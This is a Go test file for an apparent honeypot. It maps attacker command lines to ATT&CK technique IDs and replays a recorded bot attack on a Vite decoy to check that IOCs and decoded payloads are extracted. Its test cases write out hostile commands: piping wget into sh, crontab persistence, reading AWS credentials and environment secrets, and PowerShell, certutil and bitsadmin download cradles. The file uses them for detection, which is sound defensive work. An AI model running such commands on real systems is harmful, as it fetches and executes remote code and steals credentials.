package core

import (
	"bufio"
	"bytes"
	"encoding/json"
	"net"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"sync"
	"testing"
	"time"
)

// intelLog is telemetry the server writes while the test reads it.
type intelLog struct {
	mu sync.Mutex
	b  bytes.Buffer
}

func (l *intelLog) Write(p []byte) (int, error) {
	l.mu.Lock()
	defer l.mu.Unlock()
	return l.b.Write(p)
}

func (l *intelLog) String() string {
	l.mu.Lock()
	defer l.mu.Unlock()
	return l.b.String()
}

func TestCmdTechniques(t *testing.T) {
	for _, c := range []struct {
		in   string
		want []string
	}{
		{"id", []string{"T1033"}},
		{"uname -a; cat /etc/os-release; sudo -n ps aux | grep -v grep", []string{"T1057", "T1082"}},
		{"cd /tmp && wget -qO- http://203.0.113.9/x.sh | sh", []string{"T1105"}},
		{"curl -s localhost", nil},
		{"(crontab -l; echo '@reboot sh /tmp/.x/w.sh') | crontab -", []string{"T1053.003"}},
		{"cat ../.env .env.local ~/.aws/credentials 2>/dev/null", []string{"T1552.001"}},
		{"env | grep -iE 'key|token'", []string{"T1552.001"}},
		{"for p in /proc/[0-9]*/environ; do tr '\\0' '\\n' < $p; done", []string{"T1057", "T1552"}},
		{"X=1 nohup /usr/bin/find / -name x &", []string{"T1083"}},
		{"timeout 5 ss -tlnp; ip a", []string{"T1016", "T1049"}},
		{"const u=process.env.HOME; console.log(u)", nil},
		{"const h=require('https');h.get('https://a.example/i.js')", []string{"T1105"}},
		{"const w='#!/bin/sh\\npgrep -f x >/dev/null && exit 0\\n'", []string{"T1057"}},
		{"getent passwd; cat /etc/passwd", []string{"T1087.001"}},
		// Windows command lines, as the NemesIIS and web shell engines run them
		{`certutil -urlcache -f http://198.51.100.7:8090/a.exe C:\Windows\Temp\a.exe`, []string{"T1105"}},
		{`certutil.exe -urlcache -split -f "http://198.51.100.7:8090/b"`, []string{"T1105"}},
		{`certutil -decode C:\Windows\Temp\a.b64 C:\Windows\Temp\a.exe`, nil},
		{`bitsadmin /transfer j /download /priority high http://198.51.100.7/a.exe C:\Windows\Temp\a.exe`, []string{"T1105"}},
		{`powershell -c "iwr http://198.51.100.7/a.ps1 -OutFile a.ps1"`, []string{"T1105"}},
		{`powershell -nop -c "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a')"`, []string{"T1105"}},
		{`powershell (New-Object System.Net.WebClient).DownloadFile('http://198.51.100.7/a.exe','a.exe')`, []string{"T1105"}},
		{`powershell Invoke-WebRequest -Uri https://www.example.com/a -OutFile a`, []string{"T1105"}},
		{`C:\Windows\System32\curl.exe -o a.exe http://198.51.100.7/a.exe`, []string{"T1105"}},
		{`whoami & systeminfo & ipconfig /all & TASKLIST.EXE`, []string{"T1016", "T1033", "T1057", "T1082"}},
	} {
		if got := cmdTechniques(c.in); !slices.Equal(got, c.want) {
			t.Errorf("%s: %q, want %q", c.in, got, c.want)
		}
	}
	for _, id := range cmdTech {
		if _, ok := techniques[id]; !ok {
			t.Errorf("%s is not in the technique table", id)
		}
	}
	for _, r := range cmdTextTech {
		if _, ok := techniques[r.id]; !ok {
			t.Errorf("%s is not in the technique table", r.id)
		}
	}
}

// The bot of 2026-12-22 against the Vite decoy, replayed through the listener (testdata: its five
// requests, the dropper's implant addresses replaced with documentation ones): its decoded payloads
// give the implant URLs as IOCs and its commands their ATT&CK techniques.
func TestVitePayloadIntel(t *testing.T) {
	p, err := LoadPersona("../../personas/brindlewood/persona.yaml", "../../plugins")
	if err != nil {
		t.Fatal(err)
	}
	var log intelLog
	s := NewServer(p, NewTelemetry(&log))
	s.Pool, s.NoDelay = pool, true
	s.T.IOC, _ = LoadIOCs("", p)
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer ln.Close()
	go s.ServePlugin("vite", ln)
	for i := 1; i <= 5; i++ {
		uri, err := os.ReadFile(filepath.Join("testdata", "vite-payloads-20261222", string(rune('0'+i))+".uri"))
		if err != nil {
			t.Fatal(err)
		}
		c, err := net.Dial("tcp", ln.Addr().String())
		if err != nil {
			t.Fatal(err)
		}
		c.SetDeadline(time.Now().Add(60 * time.Second))
		c.Write([]byte("GET " + strings.TrimSpace(string(uri)) + " HTTP/1.1\r\nHost: 127.0.0.1:5173\r\nConnection: close\r\n\r\n"))
		if l, err := bufio.NewReader(c).ReadString('\n'); err != nil || !strings.HasPrefix(l, "HTTP/1.1 ") {
			t.Fatalf("%d.uri: %q %v", i, l, err)
		}
		c.Close()
	}
	var techs, decoded []string
	iocs := map[string][]string{}
	var vites []map[string]any
	deadline := time.Now().Add(10 * time.Second)
	for {
		techs, decoded, iocs, vites = nil, nil, map[string][]string{}, nil
		for _, l := range strings.Split(log.String(), "\n") {
			var ev map[string]any
			if json.Unmarshal([]byte(l), &ev) != nil {
				continue
			}
			switch ev["event"] {
			case "attack":
				techs = append(techs, ev["technique"].(string))
			case "ioc":
				k := ev["kind"].(string)
				iocs[k] = append(iocs[k], ev["value"].(string))
			case "payload_decoded":
				for _, x := range ev["layers"].([]any) {
					decoded = append(decoded, x.(string))
				}
			case "vite":
				vites = append(vites, ev)
			}
		}
		if len(vites) >= 5 || time.Now().After(deadline) {
			break
		}
		time.Sleep(50 * time.Millisecond)
	}
	if len(vites) != 5 {
		t.Fatalf("%d vite events", len(vites))
	}
	for _, id := range []string{"T1190", "T1059.007", "T1059.004", "T1033", "T1053.003", "T1105", "T1057", "T1083", "T1552", "T1552.001"} {
		if !slices.Contains(techs, id) {
			t.Errorf("no attack event for %s: %q", id, techs)
		}
	}
	for kind, want := range map[string][]string{
		"url":    {"http://[2001:db8:c007:a4f2::1]:8089/", "https://quiet-harbor-mpeg-sequence.trycloudflare.example/", "http://203.0.113.171:8089/", "http://203.0.113.171:80/", "http://198.51.100.150:8089/"},
		"domain": {"quiet-harbor-mpeg-sequence.trycloudflare.example"},
		"addr":   {"203.0.113.171:8089", "203.0.113.171:80", "198.51.100.150:8089"},
	} {
		for _, v := range want {
			if !slices.Contains(iocs[kind], v) {
				t.Errorf("no %s IOC %s: %q", kind, v, iocs[kind])
			}
		}
	}
	if !slices.ContainsFunc(decoded, func(l string) bool { return strings.Contains(l, "implant_node") }) {
		t.Errorf("the dropper's loader was not decoded: %d layers", len(decoded))
	}
	// the dropper ran: its node fetches are egress attempts; harvest3 stopped at its syntax error
	var dropper, harvest3 map[string]any
	for _, ev := range vites {
		calls, _ := ev["calls"].([]any)
		if len(calls) == 0 {
			continue
		}
		arg := calls[0].(map[string]any)["arg"].(string)
		switch {
		case strings.HasPrefix(arg, "D=/tmp/.x;"):
			dropper = ev
		case strings.HasPrefix(arg, `echo "@@DEEP@@"`):
			harvest3 = ev
		}
	}
	targets := map[any]bool{} // Vite evaluates the glob's options twice: two runs, the same five
	if dropper != nil {
		for _, x := range dropper["targets"].([]any) {
			targets[x] = true
		}
	}
	if len(targets) != 5 {
		t.Errorf("dropper: targets %v", targets)
	}
	if harvest3 == nil || harvest3["calls"].([]any)[0].(map[string]any)["exit"].(float64) != 2 {
		t.Errorf("harvest3: %v", harvest3)
	}
}
